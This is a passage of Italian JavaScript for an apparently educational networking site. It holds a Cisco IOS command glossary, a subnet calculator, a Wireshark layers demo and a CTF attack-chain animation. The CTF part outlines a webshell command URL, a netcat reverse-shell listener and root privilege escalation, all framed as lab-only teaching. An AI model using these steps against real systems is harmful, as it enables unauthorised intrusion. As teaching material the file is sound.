  {g:'Base', c:'no (annullare un comando)', d:'Riscrivi la stessa riga con no davanti e il router la cancella. Vale per quasi tutto: rotte, ACL, NAT, indirizzi. Per copiare la riga esatta, prima guardala con show run | include.', ex:'no ip route 0.0.0.0 0.0.0.0 10.0.0.1'},
  {g:'Base', c:'show running-config | include', d:'Filtra la configurazione e mostra solo le righe che contengono una parola. Il modo veloce per ritrovare una riga precisa (per esempio la rotta di default) senza scorrere tutto.', ex:'show run | include ip route'},
  {g:'Switch / VLAN', c:'vlan', d:'Crea una VLAN sullo switch e, con name, le dà un nome. La VLAN è una rete logica: divide uno switch fisico in più reti separate. Esempio: VLAN 10 per gli uffici, VLAN 20 per gli ospiti.', ex:'vlan 10 -> name UFFICI'},
  {g:'Switch / VLAN', c:'switchport access vlan', d:'Mette una porta dello switch dentro una VLAN (porta access = un solo dispositivo finale, un PC). Prima entri nella porta con interface, poi assegni la VLAN.', ex:'switchport access vlan 10'},
  {g:'Switch / VLAN', c:'switchport mode access', d:'Fissa la porta in modalità access: un solo dispositivo finale (un PC) in una sola VLAN. Si mette prima di switchport access vlan, ed è obbligatoria per la port security.', ex:'switchport mode access'},
  {g:'Switch / VLAN', c:'interface range', d:'Configura più porte insieme invece che una alla volta: tutto quello che scrivi dopo vale per tutte. Comodo per mettere un gruppo di porte nella stessa VLAN o attivare la port security su tutte le porte dei PC.', ex:'interface range fa0/1 - 4'},
  {g:'Switch / VLAN', c:'switchport mode trunk', d:'Trasforma una porta in trunk: un collegamento che porta TUTTE le VLAN insieme, verso un altro switch o verso il router. Ogni frame viaggia etichettato col numero della sua VLAN (standard 802.1Q). È il cavo unico che fa il lavoro di tanti.', ex:'switchport mode trunk'},
  {g:'Switch / VLAN', c:'show vlan brief', d:'Elenca le VLAN dello switch e quali porte stanno in ciascuna. Il controllo veloce per vedere se hai messo le porte nella VLAN giusta.', ex:'show vlan brief'},
  {g:'Port security', c:'switchport port-security', d:'Accende la port security su una porta access dello switch: la porta accetta solo i MAC che conosce. Non funziona sulle porte trunk (verso altri switch o il router). Con interface range la metti su più porte insieme.', ex:'interface range fa0/1 - 4'},
  {g:'Port security', c:'switchport port-security maximum', d:'Quanti dispositivi (MAC diversi) sono ammessi sulla porta. Con 1, solo il PC di quella scrivania.', ex:'switchport port-security maximum 1'},
  {g:'Port security', c:'switchport port-security mac-address sticky', d:'Lo switch impara da solo il MAC del primo dispositivo che parla sulla porta e lo memorizza (lo «incolla»). Per insegnarglielo basta un ping da quel PC.', ex:'switchport port-security mac-address sticky'},
  {g:'Port security', c:'switchport port-security violation', d:'Cosa fare se arriva un MAC sconosciuto. shutdown (il più severo) spegne la porta; restrict e protect scartano il traffico dell’intruso senza spegnerla. Con shutdown la porta va riaperta a mano: shutdown e poi no shutdown.', ex:'switchport port-security violation shutdown'},
  {g:'Port security', c:'show port-security interface', d:'Stato della protezione su una porta: Secure-up (tutto ok) o Secure-shutdown (violazione), quanti MAC sticky ha imparato e il contatore delle violazioni.', ex:'show port-security interface fa0/1'},
  {g:'Port security', c:'shutdown / no shutdown (riaprire)', d:'Dopo una violazione la porta resta spenta (Secure-shutdown) anche se ricolleghi il PC giusto. L’admin controlla chi ci ha provato e la riapre spegnendola e riaccendendola. Con shutdown da solo spegni invece le porte che non usi, così nessuno può collegarsi lì.', ex:'interface fa0/1 → shutdown → no shutdown'},
  {g:'Router on a stick', c:'interface', d:'Entra nella configurazione di una porta (o sottointerfaccia). Tutto quello che scrivi dopo vale per quella porta: IP, trunk, accensione. La porta fisica si scrive per esteso o abbreviata (gig0/0 = gigabitEthernet 0/0).', ex:'interface gigabitEthernet 0/0'},
  {g:'Router on a stick', c:'no shutdown', d:'Accende la porta (di fabbrica i router tengono le porte spente). Finché un lato è spento il collegamento resta rosso; dopo il no shutdown diventa verde. Si abbrevia no shut.', ex:'no shutdown'},
  {g:'Router on a stick', c:'interface .sottointerfaccia', d:'Il cuore del router on a stick: spezzi una porta fisica in più sottointerfacce logiche, una per VLAN. Il numero dopo il punto è solo un’etichetta, ma per chiarezza si usa quello della VLAN.', ex:'interface gigabitEthernet 0/0.10'},
  {g:'Router on a stick', c:'encapsulation dot1Q', d:'Dice alla sottointerfaccia a quale VLAN appartiene: tratta i frame etichettati con quel numero. È il collegamento vero tra sottointerfaccia e VLAN, senza questo il router on a stick non funziona.', ex:'encapsulation dot1Q 10'},
  {g:'Router on a stick', c:'ip address', d:'Assegna l’IP a una interfaccia o sottointerfaccia. Nel router on a stick l’IP della sottointerfaccia è il gateway (.1) della sua VLAN: l’indirizzo che i PC di quella rete useranno come uscita.', ex:'ip address 192.168.10.1 255.255.255.0'},
  {g:'DHCP sul router', c:'ip dhcp excluded-address', d:'Dice al router di NON regalare certi indirizzi via DHCP (tipicamente i gateway .1 e i primi, riservati a router, server e stampanti con IP fisso).', ex:'ip dhcp excluded-address 192.168.10.1 192.168.10.9'},
  {g:'DHCP sul router', c:'ip dhcp pool', d:'Crea un serbatoio di indirizzi che il router distribuisce in automatico. Dentro: network (la rete da distribuire), default-router (il gateway da consegnare ai PC), dns-server (a chi chiedere i nomi). Un pool per VLAN.', ex:'ip dhcp pool VLAN10'},
  {g:'DHCP sul router', c:'ip helper-address', d:'Serve quando il server DHCP è un dispositivo a parte, non il router: inoltra le richieste DHCP (che sono broadcast e da sole non attraversano il router) verso l’IP del server. Col router che fa da DHCP sulle sue sottointerfacce NON serve.', ex:'ip helper-address 192.168.1.50'},
  {g:'ACL', c:'access-list (estesa)', d:'Crea una regola di un’ACL estesa (numeri 100-199): permit o deny, protocollo, origine e destinazione con la wildcard (0.0.0.255 = tutta la /24). Le regole si leggono dall’alto e vince la PRIMA che corrisponde; alla fine c’è un deny nascosto, quindi chiudi con permit ip any any se il resto deve passare.', ex:'access-list 100 deny ip 192.168.20.0 0.0.0.255 192.168.10.0 0.0.0.255'},
  {g:'ACL', c:'access-list … echo-reply', d:'Il trucco dell’ACL a senso unico: lasci passare solo le RISPOSTE ai ping (echo-reply), così la VLAN 10 pinga la VLAN 20 ma la VLAN 20 non può iniziare niente verso la 10. Va messa PRIMA della riga deny, perché vince la prima regola che corrisponde.', ex:'access-list 100 permit icmp 192.168.20.0 0.0.0.255 192.168.10.0 0.0.0.255 echo-reply'},
  {g:'ACL', c:'access-list … permit ip any any', d:'L’ultima riga che lascia passare tutto il resto. Senza, il deny nascosto in fondo a ogni ACL bloccherebbe anche il traffico che volevi permettere (perfino verso il gateway).', ex:'access-list 100 permit ip any any'},
  {g:'ACL', c:'ip access-group', d:'Applica l’ACL a un’interfaccia: in = controlla il traffico che entra da lì, out = quello che esce. Nel laboratorio va in ingresso sulla sottointerfaccia della VLAN 20, il punto più vicino a chi va bloccato. Un’ACL creata ma non applicata non fa niente.', ex:'interface gig0/0.20 → ip access-group 100 in'},
  {g:'ACL', c:'show access-lists', d:'Mostra le ACL e l’ordine delle righe, con quante volte ogni riga è scattata (matches). Per cambiare l’ordine di un’ACL numerata la cancelli con no access-list 100 e la riscrivi.', ex:'show access-lists'},
  {g:'Verifiche', c:'ping', d:'Prova se un dispositivo risponde. La prova del nove del router on a stick: da un PC della VLAN 10 pinga un PC della VLAN 20. Prima (VLAN isolate) andava in timeout, dopo risponde. Il primo ping a volte fallisce per l’ARP: rilancia.', ex:'ping 192.168.20.10'},
  {g:'Verifiche', c:'show ip interface brief', d:'Tabella sintetica di tutte le interfacce: IP e stato (up/down). Il colpo d’occhio per vedere se le porte sono accese e hanno l’IP giusto. Si abbrevia show ip int br.', ex:'show ip interface brief'},
  {g:'Verifiche', c:'show ip route', d:'Mostra la tabella di routing: le reti che il router sa raggiungere. Le reti direttamente connesse (lettera C) compaiono da sole; per le altre servono rotte statiche o un protocollo di routing.', ex:'show ip route'},
  {g:'Verifiche', c:'Gateway of last resort', d:'Riga in cima all’output di show ip route. «is not set» = il router non ha una rotta di default: tutto quello che non conosce lo scarta e risponde unreachable. Se è impostata, compare anche una riga S* (rotta statica di default). L’asterisco nella legenda in alto è solo la spiegazione del simbolo.', ex:'show ip route'},
  {g:'Verifiche', c:'ping broadcast (.255)', d:'Un ping all’ultimo indirizzo della rete (il broadcast) arriva a tutti i dispositivi di quella rete, e in Packet Tracer rispondono tutti. Il .0 invece è il nome della rete, non si pinga e non si dà a nessuno. Nella realtà molti PC (Windows in testa) ignorano i ping al broadcast per sicurezza.', ex:'ping 192.168.1.255'},
  {g:'Espansione', c:'ip route', d:'Aggiunge una rotta statica: per raggiungere quella rete lontana, manda i pacchetti a questo indirizzo. Serve quando ci sono più router: ognuno conosce solo le proprie reti, le altre vanno insegnate a mano.', ex:'ip route 192.168.5.0 255.255.255.0 10.0.0.2'},
  {g:'Espansione', c:'ip route 0.0.0.0 (default)', d:'La rotta di default: se non so dove mandare un pacchetto, mandalo di qua. È l’uscita verso tutto il resto (tipicamente Internet). Lo 0.0.0.0 vuol dire qualsiasi destinazione.', ex:'ip route 0.0.0.0 0.0.0.0 10.0.0.1'},
  {g:'Espansione', c:'ip route 0.0.0.0 … interfaccia', d:'Rotta di default che invece dell’IP del prossimo router indica la porta di uscita (comoda sui cavi seriali). Dopo, nel ping verso un IP inventato (es. 8.8.8.8) non risponde più il tuo router ma quello dall’altra parte: segno che il pacchetto è uscito verso «Internet».', ex:'ip route 0.0.0.0 0.0.0.0 serial0/1/0'},
  {g:'Espansione', c:'clock rate', d:'Sul cavo seriale uno dei due lati (il DCE, quello con l’orologio sul cavo) deve dare il ritmo. Nella realtà lo fa l’apparecchio dell’operatore; in Packet Tracer lo metti tu sulla porta seriale del router collegato al lato DCE.', ex:'interface s0/1/0 → clock rate 64000'},
  {g:'NAT', c:'ip nat inside', d:'Sulle porte del router verso le TUE reti private (i PC). Dice al router: questo è il lato di casa. Va messo su ogni porta interna.', ex:'interface gig0/0 → ip nat inside'},
  {g:'NAT', c:'ip nat outside', d:'Sulla porta del router verso fuori (Internet, o il secondo router che lo simula). Dice: questo è il mondo. Se ti dà invalid input, quasi sempre è sbagliato il nome della porta: controllalo con show ip interface brief.', ex:'interface serial0/1/0 → ip nat outside'},
  {g:'NAT', c:'access-list (standard)', d:'ACL standard (numeri 1-99): guarda solo l’origine. Nel NAT non blocca niente, serve solo a dire QUALI indirizzi vanno tradotti (le tue reti private). Una riga per rete, con la wildcard.', ex:'access-list 1 permit 192.168.1.0 0.0.0.255'},
  {g:'NAT', c:'ip nat inside source list … overload', d:'La regola NAT vera e propria: gli indirizzi dell’ACL vengono sostituiti con l’IP della porta outside. overload (PAT) = tanti PC condividono un solo indirizzo pubblico; il router tiene una tabella per riconsegnare ogni risposta al PC giusto. Da fuori si vede solo l’IP del router, e da fuori non si può iniziare una conversazione verso i tuoi PC (servirebbe NAT statico o port forwarding).', ex:'ip nat inside source list 1 interface serial0/1/0 overload'},
  {g:'NAT', c:'show ip nat translations', d:'Mostra la tabella delle traduzioni: inside local (IP privato del PC) e inside global (IP della porta outside). Le voci del ping spariscono dopo circa un minuto: lancialo subito dopo il ping, sennò la vedi vuota.', ex:'do show ip nat translations'},
  {g:'NAT', c:'show ip nat statistics', d:'Riepilogo del NAT: quali porte sono inside e outside, quante traduzioni attive e quante ne ha fatte in totale. Utile quando translations è vuota perché le voci sono già scadute.', ex:'show ip nat statistics'},
];

function mountCommands(stage, cfg){
  const DATA = cfg.data || COMMANDS, PR = cfg.prompt || '$';
  const esc = s => s.replace(/[&<>]/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;'}[c]));
  const hi = (s, q) => { s = esc(s); if (!q) return s; const re = new RegExp('(' + q.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + ')', 'ig'); return s.replace(re, '<mark>$1</mark>'); };
  stage.innerHTML = `<div class="cmdbar">
    <input id="cmd-q" type="search" placeholder="Cerca un comando o cosa fa… (es. permessi, log, ip)" aria-label="Cerca comando">
    <span class="cmdcount" id="cmd-count"></span>
  </div>
  <div id="cmd-list"></div>`;
  const q = stage.querySelector('#cmd-q'), list = stage.querySelector('#cmd-list'), count = stage.querySelector('#cmd-count');
  function draw(){
    const term = q.value.trim().toLowerCase();
    const found = DATA.filter(x => !term || (x.c + ' ' + x.d + ' ' + x.g + ' ' + x.ex).toLowerCase().includes(term));
    count.textContent = term ? found.length + ' trovati' : DATA.length + ' in totale';
    if (!found.length) { list.innerHTML = '<p class="cmdempty">Nessun comando trovato per “' + esc(term) + '”.</p>'; return; }
    let html = '', g = null;
    found.forEach(x => {
      if (x.g !== g) { g = x.g; html += '<div class="cmdgroup">' + esc(g) + '</div>'; }
      html += '<div class="cmd"><span class="n">' + hi(x.c, term) + '</span><p class="d">' + hi(x.d, term) + '</p><span class="ex">' + PR + ' ' + hi(x.ex, term) + '</span></div>';
    });
    list.innerHTML = html;
  }
  q.addEventListener('input', draw);
  draw();
  return () => {};
}

function mountTree(stage, cfg){
  let run = 0, busy = false, i = 0;
  const P = { root:[340,58], home:[100,180], rdir:[250,180], etc:[410,180], var:[570,180], tmp:[100,300], bin:[250,300], proc:[410,300], usr:[570,300] };
  const W = 128, H = 54;
  function fold(id, cx, cy, label, sub){
    const x = cx - W/2;
    return `<g class="fold" data-d="${id}">
<rect class="fb" x="${x+4}" y="${cy-11}" width="48" height="15" rx="4"/>
<rect class="fb" x="${x}" y="${cy}" width="${W}" height="${H}" rx="7"/>
<text class="th fname" x="${cx}" y="${cy + (sub?22:31)}" text-anchor="middle">${label}</text>
${sub ? `<text class="ts" x="${cx}" y="${cy+40}" text-anchor="middle">${sub}</text>` : ''}</g>`;
  }
  const slots = ['home','rdir','etc','var','tmp','bin','proc','usr'];
  const kids = cfg.kids.map((k, n) => [slots[n], k[0], k[1]]);
  let links = '';
  kids.forEach(([id]) => { const [cx, cy] = P[id]; links += `<line class="flink" x1="340" y1="${P.root[1]+H}" x2="${cx}" y2="${cy-11}"/>`; });
  stage.innerHTML = `<svg viewBox="0 0 680 374" role="img" aria-label="${cfg.treeLabel || 'Albero delle cartelle'}">
<g class="flinks">${links}</g>
${fold('root', P.root[0], P.root[1], cfg.rootLabel || '/', cfg.rootSub || '')}
${kids.map(([id, l, s]) => fold(id, P[id][0], P[id][1], l, s)).join('')}
</svg>
<p class="cap"></p>
<div class="bar">
  <button class="ctl primary" id="${cfg.id}-next">Avanti</button>
  <button class="ctl" id="${cfg.id}-all">Guarda tutto</button>
  <button class="ctl" id="${cfg.id}-reset">Ricomincia</button>
  <span class="count"></span>
</div>
<div class="bar audio">
  <span class="lab">Audio</span>
  <button class="ctl tog" id="${cfg.id}-sfx">Effetti sonori</button>
  <button class="ctl tog" id="${cfg.id}-voice">Voci dei personaggi</button>
  <button class="ctl tog" id="${cfg.id}-narr">Narratore</button>
</div>`;
  const q = s => stage.querySelector(s);
  const cap = q('.cap'), cnt = q('.count'), nextBtn = q('#' + cfg.id + '-next');
  const wait = ms => new Promise(r => setTimeout(r, reduce ? Math.min(ms, 250) : ms));
  const setCap = t => { cap.textContent = t; AUDIO.narrate(t); };
  function hi(ids, spoken){
    const names = ids.map(x => x === 'root' ? 'root' : slots[x]);
    stage.querySelectorAll('.fold').forEach(g => g.classList.toggle('on', names.includes(g.dataset.d)));
    AUDIO.pop(); if (spoken) AUDIO.speak(spoken, 1.1);
  }
  const steps = cfg.steps.map(st => async () => { setCap(st.cap); hi(st.hi, st.say); await wait(st.wait || 0); });
  const upd = () => { cnt.textContent = 'Passo ' + i + ' di ' + steps.length; nextBtn.textContent = i >= steps.length ? 'Fine' : 'Avanti'; };
  async function next(){ if (busy || i >= steps.length) return; busy = true; const id = run; await steps[i](); await AUDIO.idle(); if (id !== run) return; i++; busy = false; upd(); }
  async function all(){ if (busy) return; if (i >= steps.length) reset(); const id = run; while (i < steps.length && id === run) { await next(); await wait(1300); } }
  function reset(){ AUDIO.stop(); run++; busy = false; i = 0; hi([]); setCap(cfg.treeStart || 'Premi «Avanti» per accendere le cartelle una alla volta.'); upd(); }
  nextBtn.onclick = next;
  q('#' + cfg.id + '-all').onclick = all;
  q('#' + cfg.id + '-reset').onclick = reset;
  ['sfx', 'voice', 'narr'].forEach(k => {
    const b = q('#' + cfg.id + '-' + k);
    const set = () => b.setAttribute('aria-pressed', AUDIO[k] ? 'true' : 'false');
    set();
    b.onclick = () => { AUDIO[k] = !AUDIO[k]; try { localStorage.setItem('rac-' + k, AUDIO[k] ? '1' : '0'); } catch(e) {} if (!AUDIO[k] && k !== 'sfx') AUDIO.stop(); if (AUDIO[k] && k === 'sfx') AUDIO.pop(); set(); };
  });
  reset();
  return () => { run++; AUDIO.stop(); };
}

function mountSubnet(stage, cfg){
  const toIp = n => [(n>>>24)&255,(n>>>16)&255,(n>>>8)&255,n&255].join('.');
  const bitsStr = n => { let s=''; for(let i=31;i>=0;i--) s+=(n>>>i)&1; return s; };
  const HOST = (192<<24 | 168<<16 | 1<<8 | 130)>>>0;
  const A = (192<<24 | 168<<16 | 1<<8 | 10)>>>0;
  const B = (192<<24 | 168<<16 | 1<<8 | 200)>>>0;
  stage.innerHTML = `
  <div class="snrow">
    <span class="lab">Maschera</span>
    <input id="sn-cidr" type="range" min="8" max="30" step="1" value="24" aria-label="Lunghezza della maschera (CIDR)">
    <span class="sncidr" id="sn-c">/24</span>
    <span class="snmask" id="sn-m">255.255.255.0</span>
  </div>
  <div class="snlegend"><span><i style="background:var(--accent-soft);border:1px solid var(--accent)"></i>bit di rete</span><span><i style="background:var(--panel);border:1px solid var(--line)"></i>bit host</span></div>
  <div class="snbits" id="sn-bits"></div>
  <div class="sngrid">
    <div class="sncard"><div class="k">Host utilizzabili</div><div class="v" id="sn-hosts"></div></div>
    <div class="sncard"><div class="k">Indirizzo di rete</div><div class="v" id="sn-net"></div></div>
    <div class="sncard"><div class="k">Broadcast</div><div class="v" id="sn-bc"></div></div>
    <div class="sncard"><div class="k">Intervallo usabile</div><div class="v" id="sn-range"></div></div>
  </div>
  <div class="snsame" id="sn-same"></div>
  <p class="cap" id="sn-cap" style="min-height:0;margin-top:12px"></p>`;
  const q = s => stage.querySelector(s);
  const slider = q('#sn-cidr');
  function draw(){
    const cidr = +slider.value;
    const mask = cidr===0 ? 0 : (0xFFFFFFFF << (32-cidr))>>>0;
    const net = (HOST & mask)>>>0, bc = (net | (~mask>>>0))>>>0;
    const hosts = Math.pow(2, 32-cidr) - 2;
    q('#sn-c').textContent = '/'+cidr;
    q('#sn-m').textContent = toIp(mask);
    // bit strip
    const mb = bitsStr(mask);
    let html='';
    for(let o=0;o<4;o++){
      html += '<div class="snoct">';
      for(let i=0;i<8;i++){ const idx=o*8+i; const net1 = idx<cidr; html += '<div class="snbit '+(net1?'net':'host')+'">'+mb[idx]+'</div>'; }
      html += '</div>';
      if(o<3) html += '<span class="sndot">.</span>';
    }
    q('#sn-bits').innerHTML = html;
    q('#sn-hosts').textContent = hosts.toLocaleString('it-IT');
    q('#sn-net').textContent = toIp(net);
    q('#sn-bc').textContent = toIp(bc);
    q('#sn-range').textContent = toIp((net+1)>>>0)+' – '+toIp((bc-1)>>>0);
    const same = ((A & mask)>>>0) === ((B & mask)>>>0);
    const sd = q('#sn-same');
    sd.className = 'snsame '+(same?'yes':'no');
    sd.innerHTML = 'Stessa rete? <b>192.168.1.10</b> e <b>192.168.1.200</b> con /'+cidr+': '+(same
      ? '<b>sì</b> → si parlano direttamente, senza passare dal router.'
      : '<b>no</b> → sono in reti diverse, devono passare dal gateway.');
    q('#sn-cap').textContent = cidr+' bit per la rete e '+(32-cidr)+' per gli host: '+hosts.toLocaleString('it-IT')+' dispositivi utilizzabili. '
      + (cidr===24 ? 'Questa è la classica 255.255.255.0 delle reti di casa.'
      : cidr===30 ? 'Una /30 dà solo 2 indirizzi: perfetta per il cavo tra due router.'
      : cidr<24 ? 'Meno bit di rete = una rete più grande, con più dispositivi insieme.'
      : 'Più bit di rete = reti più piccole: dividi (subnetting) per ordine e sicurezza.');
  }
  slider.addEventListener('input', draw);
  draw();
  return () => {};
}

function mountSniff(stage, cfg){
  let run = 0, busy = false, i = 0;
  stage.innerHTML = `
  <div id="sf-rows">
    <div class="snfrow" data-r="frame"><div class="l">Strato 2 · Frame (collegamento)</div><div class="v">MAC: aa:bb:cc → dd:ee:ff</div></div>
    <div class="snfrow" data-r="ip"><div class="l">Strato 3 · IP (rete)</div><div class="v">da 10.0.0.5 a 203.0.113.10 · TTL 64</div></div>
    <div class="snfrow" data-r="tcp"><div class="l">Strato 4 · TCP (trasporto)</div><div class="v" id="sf-tcp">porta 54000 → 80 (HTTP)</div></div>
    <div class="snfrow" data-r="data"><div class="l">Strato 7 · Dati (applicazione)</div><div class="v" id="sf-data">— premi Avanti —</div></div>
  </div>
  <p class="cap"></p>
  <div class="bar">
    <button class="ctl primary" id="${cfg.id}-next">Avanti</button>
    <button class="ctl" id="${cfg.id}-all">Guarda tutto</button>
    <button class="ctl" id="${cfg.id}-reset">Ricomincia</button>
    <span class="count"></span>
  </div>
  <div class="bar audio">
    <span class="lab">Audio</span>
    <button class="ctl tog" id="${cfg.id}-sfx">Effetti sonori</button>
    <button class="ctl tog" id="${cfg.id}-narr">Narratore</button>
  </div>`;
  const q = s => stage.querySelector(s);
  const cap = q('.cap'), cnt = q('.count'), nextBtn = q('#' + cfg.id + '-next');
  const wait = ms => new Promise(r => setTimeout(r, reduce ? Math.min(ms, 250) : ms));
  const setCap = t => { cap.textContent = t; AUDIO.narrate(t); };
  const on = r => { const e = q('[data-r="' + r + '"]'); if (e) e.classList.add('on'); AUDIO.pop(); };
  const row = r => q('[data-r="' + r + '"]');
  const steps = [
    async () => { setCap('Hai catturato il traffico. Ecco un pacchetto: Wireshark lo apre a strati, dal più esterno (il frame) al più interno (i dati). Premi Avanti per aprirli uno a uno.'); },
    async () => { setCap('Strato 2, il frame: gli indirizzi MAC del tratto locale. È la busta più esterna, quella che cambia a ogni router.'); on('frame'); },
    async () => { setCap('Strato 3, IP: mittente e destinatario veri del pacchetto, più il TTL. Qui vedi con chi sta parlando la macchina.'); on('ip'); },
    async () => { setCap('Strato 4, TCP: le porte. Destinazione porta 80, quindi è traffico HTTP, cioè web in chiaro. La porta ti dice già il servizio (scheda Porte).'); on('tcp'); },
    async () => { setCap('Strato 7, i dati. Essendo HTTP in chiaro, Wireshark li mostra così come sono: la richiesta e persino le credenziali del login. Chiunque catturi questo traffico le legge.'); const d = q('#sf-data'); d.textContent = 'POST /login  user=anna  pass=1234'; row('data').classList.add('on','clear'); },
    async () => { setCap('Ora lo stesso identico scambio, ma su HTTPS (porta 443). Gli strati esterni li vedi uguali: MAC, IP, e la porta 443. Ma i dati sono cifrati.'); q('#sf-tcp').textContent = 'porta 54000 → 443 (HTTPS)'; const d = q('#sf-data'); row('data').classList.remove('clear'); row('data').classList.add('enc'); d.textContent = '17 03 03 00 45  #k9$Qz…  (cifrato)'; },
    async () => { setCap('Ecco la lezione: su HTTPS vedi CHE ti colleghi a quel sito, ma non COSA scrivi. La cifratura trasforma i dati in caratteri illeggibili. Filtri utili in Wireshark: http, ip.addr==X, tcp.port==21. E sempre: cattura solo traffico tuo o autorizzato.'); await wait(100); }
  ];
  const upd = () => { cnt.textContent = 'Passo ' + i + ' di ' + steps.length; nextBtn.textContent = i >= steps.length ? 'Fine' : 'Avanti'; };
  async function next(){ if (busy || i >= steps.length) return; busy = true; const id = run; await steps[i](); await AUDIO.idle(); if (id !== run) return; i++; busy = false; upd(); }
  async function all(){ if (busy) return; if (i >= steps.length) reset(); const id = run; while (i < steps.length && id === run) { await next(); await wait(1500); } }
  function reset(){
    AUDIO.stop(); run++; busy = false; i = 0;
    stage.querySelectorAll('.snfrow').forEach(e => e.classList.remove('on','enc','clear'));
    q('#sf-tcp').textContent = 'porta 54000 → 80 (HTTP)';
    q('#sf-data').textContent = '— premi Avanti —';
    setCap('Un pacchetto catturato, da aprire strato per strato. Premi «Avanti».'); upd();
  }
  nextBtn.onclick = next;
  q('#' + cfg.id + '-all').onclick = all;
  q('#' + cfg.id + '-reset').onclick = reset;
  ['sfx', 'narr'].forEach(k => {
    const b = q('#' + cfg.id + '-' + k);
    const set = () => b.setAttribute('aria-pressed', AUDIO[k] ? 'true' : 'false');
    set();
    b.onclick = () => { AUDIO[k] = !AUDIO[k]; try { localStorage.setItem('rac-' + k, AUDIO[k] ? '1' : '0'); } catch(e) {} if (!AUDIO[k] && k !== 'sfx') AUDIO.stop(); if (AUDIO[k] && k === 'sfx') AUDIO.pop(); set(); };
  });
  reset();
  return () => { run++; AUDIO.stop(); };
}

function mountChain(stage, cfg){
  let run = 0, busy = false, i = 0;
  stage.innerHTML = `
  <div class="esclev" id="ch-lev">Fuori dalla macchina</div>
  <div id="ch-rows">
    <div class="snfrow" data-r="scan"><div class="l">1 · nmap -sV -p-</div><div class="v">servizio e VERSIONE esatta: es. app web «UploadForm 2.1» sulla porta 80</div></div>
    <div class="snfrow" data-r="ss"><div class="l">2 · searchsploit uploadform 2.1</div><div class="v">su Exploit-DB c'è: «UploadForm 2.1 - Arbitrary File Upload (RCE)»</div></div>
    <div class="snfrow" data-r="copy"><div class="l">3 · searchsploit -m 50123</div><div class="v">copia l'exploit (il numero EDB-ID) nella tua cartella</div></div>
    <div class="snfrow" data-r="read"><div class="l">4 · head exploit.py</div><div class="v">le istruzioni d'uso sono nei commenti in cima: quali argomenti vuole</div></div>
    <div class="snfrow" data-r="run"><div class="l">5 · python3 exploit.py -u http://IP</div><div class="v" id="ch-run">lanciato con i parametri giusti indicati nel file</div></div>
    <div class="snfrow" data-r="web"><div class="l">6 · trova la webshell</div><div class="v">l'exploit carica una shell e stampa l'URL: http://IP/uploads/sh.php</div></div>
    <div class="snfrow" data-r="cmd"><div class="l">7 · esegui comandi</div><div class="v" id="ch-cmd">http://IP/uploads/sh.php?cmd=id → sei www-data</div></div>
    <div class="snfrow" data-r="priv"><div class="l">8 · flag + privilege escalation</div><div class="v" id="ch-flag">user.txt · sudo -l / SUID / GTFOBins → root → root.txt</div></div>
  </div>
  <p class="cap"></p>
  <div class="bar">
    <button class="ctl primary" id="${cfg.id}-next">Avanti</button>
    <button class="ctl" id="${cfg.id}-all">Guarda tutto</button>
    <button class="ctl" id="${cfg.id}-reset">Ricomincia</button>
    <span class="count"></span>
  </div>
  <div class="bar audio">
    <span class="lab">Audio</span>
    <button class="ctl tog" id="${cfg.id}-sfx">Effetti sonori</button>
    <button class="ctl tog" id="${cfg.id}-narr">Narratore</button>
  </div>`;
  const q = s => stage.querySelector(s);
  const cap = q('.cap'), cnt = q('.count'), nextBtn = q('#' + cfg.id + '-next'), lev = q('#ch-lev');
  const wait = ms => new Promise(r => setTimeout(r, reduce ? Math.min(ms, 250) : ms));
  const setCap = t => { cap.textContent = t; AUDIO.narrate(t); };
  const on = r => { const e = q('[data-r="' + r + '"]'); if (e) e.classList.add('on'); AUDIO.pop(); };
  const setLev = (t, cls) => { lev.textContent = t; lev.className = 'esclev' + (cls ? ' ' + cls : ''); };
  const steps = [
    async () => { setCap("Il viaggio completo di un CTF: da «so che c'è un servizio» fino a una shell di root. Otto gradini. Premi Avanti."); },
    async () => { setCap("Gradino 1 — identifica il servizio. nmap -sV -p- guarda tutte le porte e ti dà servizio e VERSIONE esatta. Tutta la catena dipende da quel numero: la 2.1 è bucabile, la 2.2 magari no."); on('scan'); },
    async () => { setCap("Gradino 2 — cerca l'exploit. searchsploit cerca nella copia offline di Exploit-DB se per quel nome e quella versione esiste già un exploit pronto. Qui trova un «Arbitrary File Upload»: carichi un file ed esegui codice."); on('ss'); },
    async () => { setCap("Gradino 3 — copialo. searchsploit -m 50123 copia l'exploit (il suo numero EDB-ID) nella tua cartella di lavoro, così puoi leggerlo e modificarlo prima di lanciarlo."); on('copy'); },
    async () => { setCap("Gradino 4 — leggi le istruzioni. Mai lanciarlo alla cieca: apri l'inizio del file con head exploit.py. Nei commenti in cima c'è l'USO: quali argomenti vuole (di solito l'URL o l'IP del bersaglio) e cosa fa."); on('read'); },
    async () => { setCap("Gradino 5 — lancialo coi parametri giusti. Qui vuole l'URL: python3 exploit.py -u http://IP. (Se invece fosse una reverse shell, apriresti PRIMA un listener nc -lvnp 4444 e metteresti la TUA IP tun0 nel file.)"); on('run'); },
    async () => { setCap("Gradino 6 — trova la webshell. L'exploit carica un file .php sul server e ti stampa il suo URL, es. http://IP/uploads/sh.php. Quella pagina è la tua porta d'ingresso: esegue i comandi che le passi."); on('web'); setLev('Webshell caricata', 'user'); },
    async () => { setCap("Gradino 7 — esegui comandi dalla webshell. Le passi il comando in un parametro: http://IP/uploads/sh.php?cmd=id. Ti risponde il server: sei dentro, di solito come utente www-data. Prova whoami, ls, cat."); on('cmd'); q('#ch-cmd').textContent = 'http://IP/uploads/sh.php?cmd=whoami → www-data'; },
    async () => { setCap("Gradino 8 — flag e privilege escalation. Cerca la flag utente: find / -name user.txt 2>/dev/null, poi cat. Poi stabilizzi la shell, enumeri (sudo -l, SUID, GTFOBins) e sali a root → cat /root/root.txt. È l'animazione «Privilege escalation». Sempre solo su macchine palestra o autorizzate."); on('priv'); q('#ch-flag').textContent = 'user.txt → privesc → root → cat /root/root.txt'; q('[data-r="priv"]').classList.add('clear'); setLev('Accesso: ROOT ✓', 'root'); }
  ];
  const upd = () => { cnt.textContent = 'Passo ' + i + ' di ' + steps.length; nextBtn.textContent = i >= steps.length ? 'Fine' : 'Avanti'; };
  async function next(){ if (busy || i >= steps.length) return; busy = true; const id = run; await steps[i](); await AUDIO.idle(); if (id !== run) return; i++; busy = false; upd(); }
  async function all(){ if (busy) return; if (i >= steps.length) reset(); const id = run; while (i < steps.length && id === run) { await next(); await wait(1500); } }
  function reset(){
    AUDIO.stop(); run++; busy = false; i = 0;
    stage.querySelectorAll('.snfrow').forEach(e => e.classList.remove('on','clear'));
